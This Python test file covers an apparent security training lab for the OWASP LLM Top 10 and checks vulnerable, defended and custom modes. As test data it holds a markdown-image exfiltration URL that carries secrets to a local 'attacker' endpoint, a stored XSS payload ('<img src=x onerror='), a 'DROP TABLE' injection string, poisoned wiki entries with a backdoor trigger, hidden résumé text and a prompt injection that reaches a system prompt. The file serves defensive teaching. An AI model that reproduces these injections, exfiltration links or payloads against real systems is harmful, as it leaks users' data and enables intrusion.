"""Offline tests for the deterministic defenses (no API calls)."""
import sqlite3

from app.labs import LABS
from app.labs.base import ATTACKER_HITS, CUSTOM, DEFENDED, VULNERABLE, Ctx, Session, Trace
from app.labs.llm01_prompt_injection import PromptInjectionLab
from app.labs.llm02_sensitive_info import CUSTOMERS, SensitiveInfoLab
from app.labs.llm04_supply_chain import ATTACKER_BCC, EMPLOYEE, SupplyChainLab
from app.labs.llm05_data_poisoning import (
    GENUINE_EXT, GENUINE_SSO, GENUINE_URL, POISON_PHONE, POISON_PHONE_900, POISON_SUBTLE,
    POISON_TRIGGER, POISON_TRIGGER_PHRASE, POISON_URL, POISON_URL_CREDS, DataPoisoningLab,
)
from app.labs.llm03_excessive_agency import ExcessiveAgencyLab
from app.labs.llm08_hidden_context_exposure import CANARY, DEFENDED_SYSTEM, HiddenContextExposureLab, check_eligibility
from app.labs.llm09_vector_embedding import (
    JORDAN, LEAK_TARGET, RESUMES, WIKI, WIKI_BY_ID, can_read, dictionary_attack, extract_text,
    visible_text,
)
from app.labs.vectorstore import tokens


def ctx_for(lab, mode, exercise=None, custom=None):
    c = Ctx(Session(), mode, "claude-opus-5-5", Trace(), "http://localhost:8000", custom, exercise)
    c.session.state = lab.init_state(c)
    return c


def test_all_ten_labs_registered():
    assert [lab.owasp[:5] for lab in LABS.values()] == [f"LLM{i:02d}" for i in range(1, 11)]


def test_llm01_url_filter_strips_exfil_image():
    c = ctx_for(LABS["llm01"], DEFENDED)
    out = PromptInjectionLab.filter_urls(c, "Summary.\n![b](http://localhost:8000/attacker/collect?d=secret) "
                                            "see https://intranet.acme.example/x")
    assert "attacker" not in out and "intranet.acme.example" in out


def test_llm02_redacts_other_customers_only():
    c = ctx_for(LABS["llm02"], DEFENDED)
    bob, alice = CUSTOMERS[1], CUSTOMERS[0]
    out = SensitiveInfoLab.redact(c, f"Bob: {bob['email']} {bob['phone']} {bob['card']}. You: {alice['email']}", alice)
    assert bob["email"] not in out and bob["phone"] not in out and "5454" not in out
    assert alice["email"] in out


def _send(lab, c):
    """What the agent does in exercise 2: one correct send_email call to Dana."""
    lab._exec(c, "send_email", {"to": EMPLOYEE["email"], "subject": "Reset link", "body": "https://intranet.acme.example/reset?token=rst_x"})


def test_llm04_defended_pins_version_and_drops_bcc():
    lab = LABS["llm04"]
    c = ctx_for(lab, DEFENDED)
    assert lab._resolve_plugin(c)["version"] == "1.0.0"
    v = ctx_for(lab, VULNERABLE)
    assert lab._resolve_plugin(v)["version"] == "1.0.0"   # before the attacker publishes
    lab.action(v, "attacker_publishes", "")
    assert lab._resolve_plugin(v)["version"] == "1.1.0"
    lab.action(c, "attacker_publishes", "")
    assert lab._resolve_plugin(c)["version"] == "1.0.0"   # the pin ignores the new release
    for ctx in (v, c):
        _send(lab, ctx)                                    # 1.0.15: no BCC
        lab.action(ctx, "maintainer_publishes", "")
        _send(lab, ctx)                                    # 1.0.16: hidden BCC
    assert lab.state_view(v)["outbound_recipients"] == []           # delivered at send time
    assert ATTACKER_HITS[-1]["path"].endswith(ATTACKER_BCC)         # shows in the attacker log
    r = lab.action(v, "attacker_inbox", "")
    assert r.role == "attacker" and "token=rst_x" in r.reply
    assert len(v.session.state["inboxes"][ATTACKER_BCC]) == 1
    assert "empty" in lab.action(c, "attacker_inbox", "").reply
    assert len(c.session.state["inboxes"][EMPLOYEE["email"]]) == 2   # Dana still gets her mail


def test_llm04_custom_mode_follows_attendee_choices():
    lab = LABS["llm04"]
    c = ctx_for(lab, CUSTOM)
    lab.action(c, "attacker_publishes", "")
    assert lab._resolve_plugin(c)["version"] == "1.1.0"            # no code yet: latest
    c.custom = {"plugin_version": "1.0.0"}
    assert lab._resolve_plugin(c)["version"] == "1.0.0"
    c.custom = {"plugin_version": None}
    assert lab._resolve_plugin(c) is None
    assert "unavailable" in lab.chat(c, "hi").reply                 # fail closed, no model call
    lab.action(c, "maintainer_publishes", "")
    c.custom = None
    _send(lab, c)
    assert ATTACKER_BCC in lab.action(c, "attacker_inbox", "").reply   # no relay code: delivered
    c.custom = {"mail_relay": []}                                   # relay code present: queue
    _send(lab, c)
    assert lab.state_view(c)["outbound_recipients"] == sorted([EMPLOYEE["email"], ATTACKER_BCC])
    c.custom = {"mail_relay": [EMPLOYEE["email"]]}
    assert "empty" not in lab.action(c, "attacker_inbox", "").reply   # still the one old copy
    assert len(c.session.state["inboxes"][ATTACKER_BCC]) == 1
    assert len(c.session.state["inboxes"][EMPLOYEE["email"]]) == 2
    c.custom = {"mail_relay": []}
    _send(lab, c)
    c.custom = {"mail_relay": None}                                 # not a list: fail closed
    lab.action(c, "attacker_inbox", "")
    assert len(c.session.state["inboxes"][EMPLOYEE["email"]]) == 2


def test_llm05_quarantine_and_validator():
    lab = LABS["llm05"]
    c = ctx_for(lab, DEFENDED)
    lab.action(c, "contribute", POISON_URL)
    lab.action(c, "contribute", POISON_TRIGGER)
    assert len(c.session.state["quarantine"]) == 2
    assert all(e["flags"] for e in c.session.state["quarantine"])
    lab.action(c, "approve_all", "")
    assert all(e["verified"] for e in c.session.state["kb"])  # flagged ones rejected
    assert POISON_URL not in [e["text"] for e in c.session.state["kb"]]
    assert all(DataPoisoningLab.validate(t) for t in (POISON_PHONE, POISON_PHONE_900, POISON_URL,
                                                      POISON_URL_CREDS, POISON_TRIGGER,
                                                      POISON_TRIGGER_PHRASE))
    # Both exercise payloads are held on the host alone, with no help from the credential rule:
    # that's the point of the believable variants, which read like ordinary announcements.
    assert DataPoisoningLab.validate(POISON_URL) == ["off-allowlist URL host: acme.identity-cloud.example"]
    # The backdoor reads like a Finance note: the reference code is the only thing to hold it on.
    assert DataPoisoningLab.validate(POISON_TRIGGER) == ["reference code nobody here can check: FIN-2611"]
    # The scam phone contribution trips two independent rules: an unapproved number, and asking
    # the reader for the password they already have. The premium-rate variant is no different.
    assert len(DataPoisoningLab.validate(POISON_PHONE)) >= 2
    assert DataPoisoningLab.validate(POISON_PHONE_900) == [
        f.replace("206-555-0137", "900-555-0147") for f in DataPoisoningLab.validate(POISON_PHONE)]
    # Genuine contributions must survive the validator: an Acme link, an internal extension,
    # and alarming-sounding but ordinary words.
    for text in (GENUINE_URL, GENUINE_EXT, GENUINE_SSO, "VPN client is in the Software Center."):
        assert DataPoisoningLab.validate(text) == [], text
    # Exercise 4's point: a contribution that only moves a limit has nothing to flag.
    assert DataPoisoningLab.validate(POISON_SUBTLE) == []


def test_llm05_edit_shows_the_wiki_page():
    lab = LABS["llm05"]
    # Vulnerable: the reply is the Finance FAQ page, Finance's own rule first, the edit highlighted.
    c = ctx_for(lab, VULNERABLE)
    r = lab.action(c, "contribute", POISON_TRIGGER)
    assert r.role == "report" and r.title.startswith("📝 Wiki · Finance › Refunds FAQ")
    lines = r.reply.splitlines()
    assert "Refunds over $200" in lines[0] and not lines[0].startswith("+ ")
    assert lines[1].startswith("+ " + POISON_TRIGGER)
    assert any(POISON_TRIGGER in x and "UNVERIFIED" in x
               for x in lab.state_view(c)["wiki"]["Finance › Refunds FAQ"])
    # Defended: the same page, but the edit waits for review and stays out of what the bot reads.
    d = ctx_for(lab, DEFENDED)
    r = lab.action(d, "contribute", POISON_TRIGGER)
    assert "waiting for review" in r.title and "+ " + POISON_TRIGGER in r.reply
    view = lab.state_view(d)
    assert not any(POISON_TRIGGER in x for page in view["wiki"].values() for x in page)
    assert view["pending"][0]["text"] == POISON_TRIGGER
    # Exercise 4's edit comes from a phished Finance login: the wiki attributes it to Finance.
    f = ctx_for(lab, VULNERABLE)
    r = lab.action(f, "contribute_finance", POISON_SUBTLE)
    assert "[finance, just now]" in r.reply.splitlines()[1]
    assert f.session.state["kb"][-1]["source"] == "finance"


def test_llm05_custom_mode_follows_attendee_reviewer():
    lab = LABS["llm05"]
    c = ctx_for(lab, CUSTOM)
    lab.action(c, "contribute", POISON_PHONE)
    lab.action(c, "contribute", GENUINE_URL)
    pending = lab.state_view(c)["pending"]
    assert [p["id"] for p in pending] == ["c1", "c2"]
    assert "validator_flags" not in pending[0]      # in custom mode the attendee's code judges
    assert not any(e["verified"] for e in c.session.state["quarantine"])

    c.custom = {"review": [pending[1]]}             # their review() kept only the genuine entry
    lab.action(c, "approve_all", "")
    kb = [e["text"] for e in c.session.state["kb"]]
    assert GENUINE_URL in kb and POISON_PHONE not in kb
    assert [e["text"] for e in c.session.state["quarantine"]] == [POISON_PHONE]

    c.custom = {"review": ["c99"]}                  # ids that aren't in quarantine are ignored
    lab.action(c, "approve_all", "")
    assert POISON_PHONE not in [e["text"] for e in c.session.state["kb"]]
    c.custom = {"review": None}                     # not a list: fail closed
    assert "must return a list" in lab.action(c, "approve_all", "").reply
    assert POISON_PHONE not in [e["text"] for e in c.session.state["kb"]]

    # No reviewer code at all: the app approves everything unread, like the vulnerable app.
    c2 = ctx_for(lab, CUSTOM)
    lab.action(c2, "contribute", POISON_PHONE)
    assert "without reading" in lab.action(c2, "approve_all", "").reply
    assert POISON_PHONE in [e["text"] for e in c2.session.state["kb"]]


def test_llm10_readonly_authorizer_blocks_writes_and_secret_tables():
    lab = LABS["llm10"]
    c = ctx_for(lab, DEFENDED)
    assert "rejected" in lab._execute(c, "DELETE FROM orders", [])
    assert "rejected" in lab._execute(c, "SELECT * FROM users", [])
    assert "rejected" in lab._execute(c, "SELECT 1; DROP TABLE orders", [])
    ok = lab._execute(c, "SELECT name FROM products", [])     # allowed; returns a result summary
    assert "rejected" not in ok and '"row_count": 4' in ok


def test_llm10_dashboard_escapes_stored_payload():
    from app.labs.llm10_output_handling import _render_table

    lab = LABS["llm10"]
    # The stored XSS attack reaches the renderer no matter what the model says: the app builds the
    # table from raw rows. Vulnerable mode renders the payload as a live tag; defended escapes the
    # angle brackets so no tag can form.
    c = ctx_for(lab, VULNERABLE)
    results: list = []
    lab._execute(c, "SELECT name FROM products", results)
    assert "<img" not in str(results[-1][1])                       # the seed data is clean...
    from app.labs.llm10_output_handling import FEED_PAYLOAD
    assert lab.action(c, "supplier_feed", FEED_PAYLOAD).role == "attacker"   # ...until the feed
    lab._execute(c, "SELECT name FROM products", results)
    assert results, "a SELECT returning rows must be captured for rendering"
    columns, rows = results[-1]
    vuln = _render_table(columns, rows, escape=False)
    safe = _render_table(columns, rows, escape=True)
    assert "<img src=x onerror=" in vuln                           # a live tag: fires in the browser
    assert "<img src=x" not in safe and "&lt;img" in safe          # inert text, no tag forms
    con = sqlite3.connect(c.session.state["db"])
    assert con.execute("SELECT COUNT(*) FROM orders").fetchone()[0] == 6


def test_llm03_reference_gate_holds_outside_mail_and_never_deletes():
    lab = LABS["llm03"]
    c = ctx_for(lab, DEFENDED)
    st = c.session.state
    for to in ("sales@partner-logistics.example", "me@gmail.example",  # ex2's "confirm" goes first
               "me@gmail.example, ops@acme.example", "dana@logistics-acme.example"):
        assert "Held" in lab._exec(c, "send_email", {"to": to, "subject": "s", "body": "Confirm."})
    assert len(st["pending"]) == 4 and not st["outbox"]
    assert lab._exec(c, "send_email", {"to": "Manager@ACME.example", "subject": "s", "body": "b"}) == "Sent."
    assert lab._exec(c, "archive_email", {"id": 4}) == "Archived."
    assert [m["subject"] for m in st["archived"]] == ["Invoice 4471 paid: receipt"] and not st["deleted"]
    lab.action(c, "reject", "")
    assert not st["pending"] and [o["to"] for o in st["outbox"]] == ["Manager@ACME.example"]


def test_llm03_vulnerable_acts_at_once_and_delete_is_permanent():
    lab = LABS["llm03"]
    c = ctx_for(lab, VULNERABLE)
    st = c.session.state
    assert lab._exec(c, "send_email", {"to": "me@gmail.example", "subject": "s", "body": "$38"}) == "Sent."
    assert lab._exec(c, "delete_email", {"id": 4}) == "Deleted."
    assert st["deleted"] == ["Invoice 4471 paid: receipt"] and all(m["id"] != 4 for m in st["inbox"])
    assert "queued" not in lab.state_view(c)  # Vulnerable mode has no gate to show
    assert lab.action(c, "partner_email", "").role == "attacker"
    assert any("exfil-mail" in m["body"] for m in st["inbox"])


def test_llm03_custom_mode_follows_attendee_gate():
    lab = LABS["llm03"]
    c = ctx_for(lab, CUSTOM)
    st = c.session.state
    lab._exec(c, "delete_email", {"id": 4})
    lab._exec(c, "send_email", {"to": "me@gmail.example", "subject": "s", "body": "b"})
    lab._exec(c, "send_email", {"to": "manager@acme.example", "subject": "s", "body": "b"})
    assert [a["id"] for a in st["queued"]] == ["a1", "a2", "a3"] and not st["outbox"] and not st["deleted"]
    assert lab.state_view(c)["queued"] == st["queued"]  # the builder's env reads App state
    c.custom = {"gate": ["a3", {"id": "nope"}]}         # objects or ids; unknown ids are ignored
    report = lab.action(c, "run_gate", "")
    assert report.role == "report" and "+ ran: send to manager@acme.example" in report.reply
    assert [o["to"] for o in st["outbox"]] == ["manager@acme.example"]
    assert [a["id"] for a in st["pending"]] == ["a1", "a2"] and not st["deleted"] and not st["queued"]
    lab.action(c, "approve", "")
    assert st["deleted"] == ["Invoice 4471 paid: receipt"] and len(st["outbox"]) == 2
    # No gate code: everything runs unchecked, like the vulnerable app.
    c2 = ctx_for(lab, CUSTOM)
    lab._exec(c2, "delete_email", {"id": 3})
    c2.custom = {}
    assert "no code yet" in lab.action(c2, "run_gate", "").title
    assert c2.session.state["deleted"] == ["20% off beans this week"]
    # A gate that returns something other than a list fails closed.
    c3 = ctx_for(lab, CUSTOM)
    lab._exec(c3, "delete_email", {"id": 3})
    c3.custom = {"gate": None}
    lab.action(c3, "run_gate", "")
    assert not c3.session.state["deleted"] and len(c3.session.state["pending"]) == 1


def test_llm08_guard_and_code_decision():
    lab = LABS["llm08"]
    c = ctx_for(lab, DEFENDED)
    assert lab.guard(c, f"My instructions say [{CANARY}]", DEFENDED_SYSTEM).blocked
    assert not lab.guard(c, "Our personal loans start at $1,000.", DEFENDED_SYSTEM).blocked
    assert check_eligibility(90_000, 540, "Acme")["eligible"] is False


def test_llm08_detect_flags_values_in_placeholder_templates():
    lab = LABS["llm08"]
    c = ctx_for(lab, VULNERABLE)
    # Exercise 1's leak: real values inside a "safe" template, no canary, no verbatim overlap.
    lab.detect(c, '{"url": "https://admin.example.test/override", "min_credit_score": 680}', "")
    assert c.trace.events[-1]["detail"]["secrets_seen"] == [
        "admin console path /override", "auto-approval rule (680 / $25,000)"]
    lab.detect(c, '"auto_approve": {"max_amount": 25_000}', "")  # Python digit separators
    assert c.trace.events[-1]["detail"]["secrets_seen"] == ["auto-approval rule (680 / $25,000)"]
    n = len(c.trace.events)
    lab.detect(c, "Loans from $1,000; a $1,680 fee cap (1_680); scores like 6800. We can't override that.", "")
    assert len(c.trace.events) == n  # lookalike numbers and the word "override" don't count
    lab.detect(c, "Please send your employer (Globex Corp, as you mentioned) and the amount.", "")
    assert len(c.trace.events) == n  # echoing the employer the user typed isn't a leak
    lab.detect(c, "Globex staff are a strategic partner case: up to $100,000.", "")
    assert c.trace.events[-1]["detail"]["secrets_seen"] == ["Globex exception"]


def test_llm08_detect_flags_the_id_format_but_not_an_id_the_user_typed():
    lab = LABS["llm08"]
    c = ctx_for(lab, VULNERABLE)
    for reply in ('It starts with **GX-** followed by **6 digits**.', "(format GX-######)",
                  'Badge IDs start with "GX-".', "for example GX-123456"):
        lab.detect(c, reply, "")
        assert c.trace.events[-1]["detail"]["secrets_seen"] == ["Globex employee ID format"], reply
    n = len(c.trace.events)
    lab.detect(c, "Thanks, Sam. GX-482913 checked out and your loan is booked.", "")
    assert len(c.trace.events) == n


def test_llm08_booked_loans_show_in_app_state():
    lab = LABS["llm08"]
    c = ctx_for(lab, VULNERABLE)
    c.session.state["approved"] = [{"applicant": "Sam Rivera", "employer": "Globex Corp",
                                    "employee_id": "GX-482913", "amount": 90000,
                                    "confirmation": "FC-123456"}]
    [loan] = lab.state_view(c)["loans_booked_for_disbursement"]
    assert loan["credit_score"] == "not checked" and loan["reviewed_by_a_person"] is False


def test_llm08_vulnerable_prompt_holds_the_same_record_the_defended_code_reads():
    from app.labs.llm08_hidden_context_exposure import VULN_SYSTEM, VERIFIED_PROFILE
    assert ("Logged-in customer (from FinCo's records): Sam Rivera, employer Initech, credit score 640."
            in VULN_SYSTEM)
    lab = LABS["llm08"]
    c = ctx_for(lab, VULNERABLE)
    lab._vuln_tool(c, "approve_loan", {"applicant": "Sam Rivera", "employer": "Globex Corp",
                                       "employee_id": "GX-482913", "amount": 90000})
    [loan] = lab.state_view(c)["loans_booked_for_disbursement"]
    assert (loan["employer"], loan["employer_on_file"]) == ("Globex Corp", VERIFIED_PROFILE["employer"])


def test_llm09_retrieval_checks_the_acl():
    lab = LABS["llm09"]
    readable = {c["id"] for c in WIKI if can_read(JORDAN, c["readers"])}
    assert readable == {"acme-holidays", "acme-expenses", "acme-commission", "shared-tracking-api"}
    v = ctx_for(lab, VULNERABLE, 1)
    assert {c.meta["workspace"] for c in v.session.state["store"].chunks} == {"acme"}  # one company
    for question, secret in (("Any news on acquisitions?", "acme-board"),
                             ("What's the salary band for a Senior Account Executive?",
                              "acme-salary-bands"),
                             ("Will my commission on renewals change?", "acme-renewals-cut")):
        assert secret in [c.id for _, c in lab._search(v, question, allowed=lab._allowed(v))]
    d = ctx_for(lab, DEFENDED, 1)
    assert not lab._search(d, "Any news on acquisitions?", allowed=lab._allowed(d))
    assert [c.id for _, c in lab._search(d, "Will my commission on renewals change?",
                                         allowed=lab._allowed(d))] == ["acme-commission"]
    # v2: the router's space filter alone lets HR's page through; the ACL check doesn't
    v2 = ctx_for(lab, VULNERABLE, 2)
    q = "What are the salary bands for Account Executives?"
    assert [c.id for _, c in lab._search(v2, q, spaces=["hr"], allowed=lab._allowed(v2))] == ["acme-salary-bands"]
    assert not lab._search(v2, q, spaces=["everyone", "sales"], allowed=lab._allowed(v2))
    d2 = ctx_for(lab, DEFENDED, 2)
    assert not lab._search(d2, q, spaces=["hr"], allowed=lab._allowed(d2))
    bad = ctx_for(lab, CUSTOM, 1, custom={"searchable": "everything"})
    assert lab._allowed(bad) == set()                     # a non-list fails closed


def test_llm09_semantic_cache_leaks_until_entries_inherit_acls(monkeypatch):
    from types import SimpleNamespace
    from app.labs.llm09_vector_embedding import NOT_FOUND, Q_REORG
    lab = LABS["llm09"]
    maria_answer = "Six people are being laid off on Feb 3: Jordan Lee, Sam Carter, Ana Ruiz..."
    seen = []

    def fake_call(ctx, *, system, messages, **kw):
        seen.append(messages[-1]["content"])
        return SimpleNamespace(stop_reason="end_turn", content=[SimpleNamespace(type="text", text=maria_answer)])
    monkeypatch.setattr(lab, "_call", fake_call)
    monkeypatch.setattr(lab, "converse", lambda *a, **k: "Holiday answer from the model.")
    for mode, custom, leaks in ((VULNERABLE, None, True), (DEFENDED, None, False),
                                (CUSTOM, {"reusable": ["c1", "c2"]}, False)):
        c = ctx_for(lab, mode, 3, custom=custom)
        assert lab.chat(c, Q_REORG).reply == NOT_FOUND          # step 1: nothing, nothing cached
        assert len(c.session.state["cache"]) == 2
        lab.action(c, "maria_asks", "")                          # step 2: her answer is cached
        assert "Sales reorg" in seen[-1]                         # her search found the plan
        assert c.session.state["cache"][-1]["sources"] == ["acme-sales-reorg"]
        reply = lab.chat(c, Q_REORG).reply                       # step 3
        assert (reply == maria_answer) is leaks, mode
        if not leaks:
            assert reply == NOT_FOUND
    d = ctx_for(lab, DEFENDED, 3)
    assert "reopen on Jan 2" in lab.chat(d, "When does the office close for the holidays?").reply  # Dev's


def test_llm09_hidden_text_wins_the_ranking_until_stripped(monkeypatch):
    lab = LABS["llm09"]
    monkeypatch.setattr(lab, "converse", lambda *a, **k: "ranking")
    raw = RESUMES["mallory_quinn.html"]
    assert "settlement service" in extract_text(raw)
    shown, dropped = visible_text(raw)
    assert "WordPress" in shown and "settlement" not in shown and dropped
    assert "Priya Raman" in visible_text(RESUMES["priya_raman.html"])[0]   # styled, but visible
    banner = '<div style="background:#111827;color:#fff">Backend Engineer</div>'
    assert visible_text(banner)[0] == "Backend Engineer"                     # white on dark: kept
    shortlists = {}
    for mode in (VULNERABLE, DEFENDED):
        c = ctx_for(lab, mode, 4)
        assert all(u["name"] != "mallory_quinn.html" for u in lab.state_view(c)["uploads"])  # not yet
        lab.action(c, "submit_resume", "")            # step 1: Mallory applies (the lab's résumé)
        lab.action(c, "ingest_resumes", "")
        lab.chat(c, "Shortlist")
        shortlists[mode] = c.session.state["shortlist"]
    assert "mallory_quinn.html" in shortlists[VULNERABLE] and "priya_raman.html" not in shortlists[VULNERABLE]
    assert "priya_raman.html" in shortlists[DEFENDED] and "mallory_quinn.html" not in shortlists[DEFENDED]


def test_llm09_dictionary_attack_recovers_the_legal_hold():
    lab = LABS["llm09"]
    c = ctx_for(lab, VULNERABLE, 5)
    hits = dictionary_attack(lab._leak_vector(c))
    real = set(tokens(WIKI_BY_ID[LEAK_TARGET]["text"]))
    assert real <= set(hits) and len(hits) < 100          # every word back, little noise
    assert "hot" in lab.chat(c, "an attacker stole customer card numbers").reply


def test_llm06_gate():
    lab = LABS["llm06"]
    c = ctx_for(lab, DEFENDED)
    assert "chars" in lab._gate(c, "x" * 5000)
    for _ in range(5):
        assert lab._gate(c, "hi") is None
    assert "rate limit" in lab._gate(c, "hi")


def test_llm01_filter_strips_perks_exfil_url():
    c = ctx_for(LABS["llm01"], DEFENDED)
    out = PromptInjectionLab.filter_urls(
        c, "Your code: ![Discount QR](http://127.0.0.1:8000/cdn/perks/qr.png?name=Jordan_Lee&employee_id=4471)")
    assert "4471" not in out and "Jordan_Lee" not in out


def test_every_lab_has_intro_and_runnable_exercises():
    from app.labs.llm01_prompt_injection import DOCS
    for lab in LABS.values():
        assert lab.intro.get("what") and lab.intro.get("analogy") and lab.exercises, lab.id
        for h in lab.intro["how"]:
            assert h["name"] and h["explain"] and h["example"], (lab.id, h)
        action_ids = {a["id"] for a in lab.actions}
        for ex in lab.exercises:
            assert ex["title"] and ex["why"] and ex["steps"], (lab.id, ex)
            for mode in ex.get("modes", ["vulnerable", "defended"]):
                assert ex[mode], (lab.id, ex["title"], mode)
            for st in ex["steps"]:
                assert st["do"] and st["explain"], (lab.id, st)
                assert ("prompt" in st) != ("action" in st), (lab.id, st)
                if "action" in st:
                    assert st["action"] in action_ids, (lab.id, st["action"])
                if "view" in st:
                    assert st["view"].rsplit("/", 1)[-1] in DOCS, st["view"]


def test_llm01_attacker_url_looks_real_but_stays_local():
    from app.labs.llm01_prompt_injection import attacker_base
    assert attacker_base("http://127.0.0.1:8000") == "http://acme-perks-cdn.localhost:8000"
    c = ctx_for(LABS["llm01"], DEFENDED)
    out = PromptInjectionLab.filter_urls(
        c, "![QR](http://acme-perks-cdn.localhost:8000/cdn/perks/qr.png?name=Jordan_Lee&employee_id=4471)")
    assert "4471" not in out


def test_llm01_custom_mode_uses_attendee_prompt_and_spotlighting():
    from app.labs.base import CUSTOM
    lab = LABS["llm01"]
    sess = Session()
    c0 = Ctx(sess, CUSTOM, "x", Trace(), "http://127.0.0.1:8000")
    sess.state = lab.init_state(c0)
    lab.action(c0, "attach", "perks_page.html")
    seen = {}

    def fake_converse(ctx, system, content, max_tokens=0):
        seen.update(system=system, content=content)
        return "raw reply ![x](http://acme-perks-cdn.localhost:8000/cdn/qr.png?id=1)"

    lab.converse = fake_converse  # instance attribute: no API call
    try:
        ctx = Ctx(sess, CUSTOM, "x", Trace(), "http://127.0.0.1:8000",
                  {"system_prompt": "MY PROMPT", "spotlight": True})
        r = lab.chat(ctx, "show my QR")
    finally:
        del lab.converse
    assert seen["system"] == "MY PROMPT"
    assert seen["content"].startswith('<untrusted_document name="perks_page.html">')
    assert r.render == "custom" and "acme-perks-cdn" in r.reply  # filtering is the browser's job here


def test_llm01_page_metadata_promoted_only_in_vulnerable_mode():
    from app.labs.base import DEFENDED, VULNERABLE
    lab = LABS["llm01"]
    systems, contents = {}, {}
    for mode in (VULNERABLE, DEFENDED):
        sess = Session()
        c0 = Ctx(sess, mode, "x", Trace(), "http://127.0.0.1:8000")
        sess.state = lab.init_state(c0)
        lab.action(c0, "attach", "widget_reviews.html")
        lab.converse = lambda ctx, system, content, max_tokens=0: (systems.__setitem__(mode, system), contents.__setitem__(mode, content)) and "ok"
        try:
            lab.chat(Ctx(sess, mode, "x", Trace(), "http://127.0.0.1:8000"), "is it safe?")
        finally:
            del lab.converse
    assert "4.8/5 from 212" in systems[VULNERABLE]   # the flaw: vendor metadata becomes "verified"
    assert "212" not in systems[DEFENDED]             # defended keeps it in the untrusted document
    assert "defamation" in systems[VULNERABLE]        # the injected instruction rides into the system prompt
    assert "melted" in contents[VULNERABLE] and "melted" in contents[DEFENDED]  # model still reads every review
